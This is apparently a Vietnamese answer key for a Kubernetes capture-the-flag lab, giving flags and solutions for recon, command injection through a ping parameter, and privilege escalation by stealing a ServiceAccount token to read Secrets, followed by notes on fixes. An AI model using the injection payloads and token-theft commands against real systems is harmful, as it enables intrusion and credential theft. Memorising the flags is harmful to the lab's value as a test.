# Đáp án CTF — CHỈ MỞ SAU KHI ĐÃ THỬ

> Mở file này sau ít nhất 30 phút thử. Đọc đáp án sớm sẽ làm mất phần học chính.

## Flag

| Thử thách | Flag |
|---|---|
| A — Recon | `CTF{robots_txt_leaked_backup}` |
| B — Command injection | `CTF{cmd_injection_got_shell}` |
| C — Leo quyền | `CTF{sa_token_to_secret_pivot}` |

## Lời giải A — Recon

Trong pod `attacker`:

```sh
wget -qO- http://portal:8080/robots.txt
# User-agent: *
# Disallow: /backup/

wget -qO- http://portal:8080/backup/config.bak
# ...
# flag_a = CTF{robots_txt_leaked_backup}
```

Đã kiểm chứng: cả hai lệnh trả về nội dung như trên.

Điểm cần ghi nhớ: `robots.txt` không phải cơ chế bảo mật, nó chỉ là gợi ý cho công cụ tìm kiếm. Nó lại làm lộ đường dẫn bị "cấm".

## Lời giải B — Command injection

Endpoint `diag` đưa `host` vào `sh -c "ping -c 1 -W 1 $host"` mà không kiểm tra.

Từ pod `attacker`:

```sh
curl -s "http://diag:8080/cgi-bin/ping?host=127.0.0.1%3Bcat%20/etc/ctf/rce_flag.txt"
```

Output (rút gọn):
```text
PING 127.0.0.1 (127.0.0.1): 56 data bytes
64 bytes from 127.0.0.1: seq=0 ttl=64 time=0.688 ms
...
CTF{cmd_injection_got_shell}
```

Đã kiểm chứng.

Giải thích: `%3B` là `;`, `%20` là khoảng trắng. `;` cho phép chạy lệnh thứ hai sau `ping`.

## Lời giải C — Leo quyền bằng ServiceAccount token

Bước 1: dùng injection để lấy token của `diag-sa`:

```sh
TOKEN=$(curl -s "http://diag:8080/cgi-bin/ping?host=127.0.0.1%3Bcat%20/var/run/secrets/kubernetes.io/serviceaccount/token" | grep '^eyJ' | head -1)
```

Bước 2: dùng token gọi API từ pod `attacker`:

```sh
curl -sk -H "Authorization: Bearer $TOKEN" \
  https://kubernetes.default.svc/api/v1/namespaces/ctf-lab/secrets
```

Trong output có:

```json
{ "name": "vault-keys", "data": { "flag": "Q1RGe3NhX3Rva2VuX3RvX3NlY3JldF9waXZvdH0=", ... } }
```

Bước 3: giải mã base64:

```sh
echo "Q1RGe3NhX3Rva2VuX3RvX3NlY3JldF9waXZvdH0=" | base64 -d
# CTF{sa_token_to_secret_pivot}
```

Đã kiểm chứng: token dài 1177 ký tự, API trả danh sách Secret, và giải mã ra đúng flag.

Kiểm tra phạm vi quyền:
```sh
curl -sk -o /dev/null -w "%{http_code}\n" -H "Authorization: Bearer $TOKEN" \
  https://kubernetes.default.svc/api/v1/namespaces/demo/secrets
# 403
```
Đã kiểm chứng: `403` ở namespace `demo`, nghĩa là quyền của `diag-sa` chỉ giới hạn trong `ctf-lab`.

Giải thích: `base64 -d` giải mã base64. Secret không phải mã hóa. Ai đọc được object Secret đều đọc được giá trị.

## Ghi chú hướng dẫn

- Đây là chuỗi tấn công đầy đủ: thu thập → thực thi lệnh → leo quyền. Mỗi bước dựa vào bước trước.
- Lỗi thật có thể sửa: đặt `automountServiceAccountToken: false` cho `diag-sa`, bỏ `get,list` trên Secret, không đưa đầu vào người dùng vào shell.
- Lỗi chỉ có trong lab: `portal` không cần `robots.txt` cho việc vận hành; file backup không cần nằm trong web root.
